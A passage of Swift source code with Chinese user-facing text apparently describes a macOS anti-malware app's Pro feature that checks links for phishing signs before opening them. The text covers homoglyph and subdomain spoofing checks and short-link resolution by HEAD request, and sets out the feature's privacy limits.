                • 判定与手动链接检查器的分析相同(这台 Mac 的威胁列表、知名品牌的同形字伪装、子域名伪装、高风险顶级域名)。采用与链接保护相同的结论(允许、警告、拦截)，只有警告和拦截的链接才弹出确认窗口。默认回答是“不打开”。
                • 没有 Pro 时(例如许可已失效)，不做确认，所有链接都直接交给原来的浏览器。
                • 分析未发现问题的链接，还会与本机的路径列表（钓鱼网页的完整 URL）比对。比对只读取本机文件。
                • 对于短链接（22 个名称），向短链接服务发送一次 HEAD 读取跳转目标，并按目标页面判定。若目标被标记，确认窗口的第一个理由会显示其主机名。无法得知目标时（离线、服务不返回跳转等），仍按以往判定短链接本身。
                • 不读取邮件正文，也看不到应用在内置浏览器中打开的链接。唯一的通信是：遇到短链接时，向短链接服务发送一次 HEAD。不连接目标页面，不记录 URL 和目标，也不向开发者发送任何内容。其他链接不会产生任何通信。
                """,
                recommendation: "通过“恶意软件防护”菜单中的“打开链接前先检查 (Pro)…”开启或关闭。也可以在“系统设置”>“桌面与程序坞”中自行选择默认网页浏览器。预设不会自动切换此设置。"
            ),
        ]
    }
}
